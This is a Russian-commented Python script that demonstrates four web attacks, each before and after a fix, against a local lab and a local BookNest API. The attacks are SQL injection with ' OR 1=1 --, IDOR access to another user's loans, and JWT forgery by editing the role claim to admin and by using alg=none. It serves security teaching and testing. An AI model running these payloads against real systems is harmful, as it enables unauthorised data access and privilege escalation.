"""Четыре атаки: до и после исправления. Нужны запущенные стенд (8099) и BookNest API (8001).

Запуск: python attacks.py   (пароль демо-пользователей — в переменной DEMO_PASSWORD)
"""

import base64
import json
import os
import urllib.error
import urllib.parse
import urllib.request

LAB = "http://127.0.0.1:8099"
API = "http://127.0.0.1:8001/api/v1"


def call(url, headers=None, form=None):
    data = urllib.parse.urlencode(form).encode() if form else None
    try:
        with urllib.request.urlopen(urllib.request.Request(url, data, headers or {})) as r:
            return r.status, json.load(r)
    except urllib.error.HTTPError as e:
        return e.code, json.load(e)


def b64(data: dict) -> str:
    return base64.urlsafe_b64encode(json.dumps(data).encode()).rstrip(b"=").decode()


print("1. SQL-инъекция: q = ' OR 1=1 --")
attack = urllib.parse.quote("' OR 1=1 --")
print("   /bad  ", *call(f"{LAB}/bad/books?q={attack}"))
print("   /good ", *call(f"{LAB}/good/books?q={attack}"))
print("   BookNest", call(f"{API}/books?q={attack}")[1]["total"], "книг найдено")

print("2. IDOR на стенде: anna запрашивает выдачу boris")
print("   /bad  ", *call(f"{LAB}/bad/loans/2", {"X-User": "anna"}))
print("   /good ", *call(f"{LAB}/good/loans/2", {"X-User": "anna"}))

password = os.environ["DEMO_PASSWORD"]
token = call(f"{API}/auth/token", form={"username": "reader1@booknest.test", "password": password})[1]["access_token"]
header, payload, signature = token.split(".")
claims = json.loads(base64.urlsafe_b64decode(payload + "=="))
print("3. Подделка токена BookNest. Payload читается без ключа:")
print("  ", claims)
forged = f"{header}.{b64({**claims, 'role': 'admin'})}.{signature}"
print("   свой токен        ", *call(f"{API}/auth/me", {"Authorization": f"Bearer {token}"}))
print("   role = admin      ", *call(f"{API}/auth/me", {"Authorization": f"Bearer {forged}"}))
unsigned = f"{b64({'alg': 'none', 'typ': 'JWT'})}.{b64({**claims, 'role': 'admin'})}."
print("   alg = none        ", *call(f"{API}/auth/me", {"Authorization": f"Bearer {unsigned}"}))

print("4. IDOR в BookNest: reader1 запрашивает свою выдачу 3 и чужую выдачу 5")
print("   GET /loans/3 ", call(f"{API}/loans/3", {"Authorization": f"Bearer {token}"})[0])
print("   GET /loans/5 ", *call(f"{API}/loans/5", {"Authorization": f"Bearer {token}"}))
